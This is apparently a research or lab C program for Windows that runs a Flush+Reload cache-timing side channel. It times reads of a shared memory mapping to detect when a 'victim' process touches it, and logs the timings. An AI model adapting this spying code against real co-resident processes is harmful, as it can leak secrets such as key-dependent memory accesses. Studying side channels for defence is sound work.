#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <inttypes.h>
#include <intrin.h>
#include <immintrin.h>

#ifndef CREATE_WAITABLE_TIMER_HIGH_RESOLUTION
#define CREATE_WAITABLE_TIMER_HIGH_RESOLUTION 0x00000002
#endif


#define SLEEP_TIME_MICROSEC 5
#define THRESHOLD_SCALING 0.75
#define TESTING_THRESHOLD_SAMPLES 1
#define ROLLING_MEDIAN_SAMPLES 40000


#define BUF_SIZE 2
char szName[] = "MyFileMappingObject";




void sleep_us(HANDLE timer, LONGLONG microseconds) {

    // Negative values indicate relative time in 100-nanosecond intervals
    LARGE_INTEGER dueTime;
    dueTime.QuadPart = -(microseconds * 10);

    if (!SetWaitableTimer(timer, &dueTime, 0, NULL, NULL, FALSE)) {
        printf("SetWaitableTimer failed: %lu\n", GetLastError());
        return;
    }

    WaitForSingleObject(timer, INFINITE);
}


void wait_loop(LONGLONG microseconds) {
    for (volatile unsigned int i = 0; i < microseconds*1000; i++) {
        _mm_pause();
    }
}






int compare(const void *a, const void *b) {
    uint64_t int_a = *(const uint64_t *)a;
    uint64_t int_b = *(const uint64_t *)b;
    return (int_a > int_b) - (int_a < int_b); // Safe comparison to prevent integer overflow
}

uint64_t findMedian(uint64_t arr[], uint64_t n) {
    // 1. Sort the array in ascending order
    qsort(arr, n, sizeof(uint64_t), compare);

    // 2. If the number of elements is even, average the two middle elements
    if (n % 2 == 0) {
        return (arr[(n/2)-1] + arr[n/2])/2;
    } 
    // 3. If odd, return the exact middle element
    else {
        return arr[n / 2];
    }
}

uint64_t findFirstQuartile(uint64_t arr[], uint64_t n) {
    // 1. Sort the array in ascending order
    qsort(arr, n, sizeof(uint64_t), compare);

    return arr[n / 10];
}


int count_below_threshold(uint64_t testing_timings[], int TESTING_SAMPLES, uint64_t threshold){
    int below_threshold = 0;
    for(int i=0; i<TESTING_SAMPLES; i++){
        if(testing_timings[i]<threshold){
            below_threshold++;
        }
    }
    return below_threshold;
}












int main()
{

   SetThreadAffinityMask(GetCurrentThread(), 1);

   HANDLE hMapFile;
   char* pBuf;

   hMapFile = OpenFileMapping(
                   FILE_MAP_ALL_ACCESS,   // read/write access
                   FALSE,                 // do not inherit the name
                   szName);               // name of mapping object

   if (hMapFile == NULL){
      printf("Could not open file mapping object (%d).\n", GetLastError());
      return 1;
   }

   pBuf = (char *) MapViewOfFile(hMapFile, // handle to map object
               FILE_MAP_ALL_ACCESS,  // read/write permission
               0,
               0,
               BUF_SIZE);

   if (pBuf == NULL){
      printf("Could not map view of file (%d).\n", GetLastError());
      CloseHandle(hMapFile);
      return 1;
   }

    unsigned char checksum = 0;

    volatile const char* target = (volatile const char*) pBuf;

    HANDLE hTimer = CreateWaitableTimerExW(
        NULL,
        NULL,
        CREATE_WAITABLE_TIMER_HIGH_RESOLUTION,
        TIMER_ALL_ACCESS
    );

    if (hTimer == NULL) {
        printf("CreateWaitableTimerExW failed: %lu\n", GetLastError());
        UnmapViewOfFile(pBuf);
        CloseHandle(hMapFile);
        return 1;
    }


   printf("\nWarming up...");

   #define WARMINGUP_SAMPLES 40000

   for(int i=0; i<WARMINGUP_SAMPLES; i++){
        uint64_t start, end;
        unsigned int aux;

        _mm_lfence();
        start = __rdtsc();
        _mm_lfence();
        char a = *target;
        end = __rdtscp(&aux);
        _mm_lfence();

        //timings[i] = end - start;
        _mm_clflush(pBuf);
        _mm_mfence();

        checksum ^= a;  // Statement to make sure a is used, so compiler does not optimize it away
        //sleep_us(hTimer, SLEEP_TIME_MICROSEC);
    }

    printf("\nWarming up completed!\n");

    printf("\nProfiling...");

    #define PROFILING_SAMPLES 500
    uint64_t timings[PROFILING_SAMPLES];

    for(int i=0; i<PROFILING_SAMPLES; i++){
        uint64_t start, end;
        unsigned int aux;

        _mm_lfence();
        start = __rdtsc();
        _mm_lfence();
        char a = *target;
        end = __rdtscp(&aux);
        _mm_lfence();

        timings[i] = end - start;
        _mm_clflush(pBuf);
        _mm_mfence();

        checksum ^= a;  // Statement to make sure a is used, so compiler does not optimize it away
        //sleep_us(hTimer, SLEEP_TIME_MICROSEC);
        wait_loop(SLEEP_TIME_MICROSEC);
    }

    FILE *fptr = fopen("alternatetimings.txt", "w");
    for (int i = 0; i < PROFILING_SAMPLES; i++)
    {
        fprintf(fptr, "%llu\n", (unsigned long long)timings[i]);
        //printf("%llu\n", (unsigned long long)timings[i]);
    }
    //fclose(fptr);

    uint64_t median = findMedian(timings, PROFILING_SAMPLES);

    printf("\nProfiling completed!\n");
    printf("Median : %" PRIu64 "\n", median);
    printf("Threshold : %f\n\n", median*THRESHOLD_SCALING);


    printf("\nStarting spying on victim...\n");

    #define TESTING_SAMPLES 100
    uint64_t testing_timings[TESTING_SAMPLES];

    uint64_t rolling_timings[ROLLING_MEDIAN_SAMPLES];  
    int rolling_count = 0;

    while(1){
        for(int i=0; i<TESTING_SAMPLES; i++){
            //printf("%s\n", pBuf);
            //scanf("%d", &temp);

            uint64_t start, end;
            unsigned int aux;

            _mm_lfence();
            start = __rdtsc();
            _mm_lfence();
            char a = *target;
            end = __rdtscp(&aux);
            _mm_lfence();

            //printf("%llu\n", (unsigned long long)(end - start));
            testing_timings[i] = end - start;

            rolling_timings[rolling_count] = end - start;
            rolling_count++;

            _mm_clflush(pBuf);
            _mm_mfence();

            checksum ^= a;
            //Sleep(1);
            //sleep_us(hTimer, SLEEP_TIME_MICROSEC);
            wait_loop(SLEEP_TIME_MICROSEC);
        }

        for (int i = 0; i < TESTING_SAMPLES; i++)
        {
            fprintf(fptr, "%llu\n", (unsigned long long)testing_timings[i]);
            //printf("%llu\n", (unsigned long long)timings[i]);
        }

        //uint64_t current_median = findFirstQuartile(testing_timings, TESTING_SAMPLES);
        int below_threshold = count_below_threshold(testing_timings, TESTING_SAMPLES, (uint64_t)(median*THRESHOLD_SCALING));
        if(below_threshold >= TESTING_THRESHOLD_SAMPLES){
            //printf("Victim highly likely accessing memory!! ");
            printf("Victim highly likely accessing memory!! Current below_threshold %" PRIu64 "\n", below_threshold);
        }
        //printf("Current Median %" PRIu64 "\n", current_median);


        // Recalculate median after every ROLLING_MEDIAN_SAMPLES testing samples
        if(rolling_count == ROLLING_MEDIAN_SAMPLES){
            median = findMedian(rolling_timings, ROLLING_MEDIAN_SAMPLES);
            printf("Updated rolling median : %" PRIu64 "   ", median);
            printf("Updated threshold : %f\n", median*THRESHOLD_SCALING);
            rolling_count = 0;
        }

    }


   UnmapViewOfFile(pBuf);
   CloseHandle(hMapFile);

   return 0;
}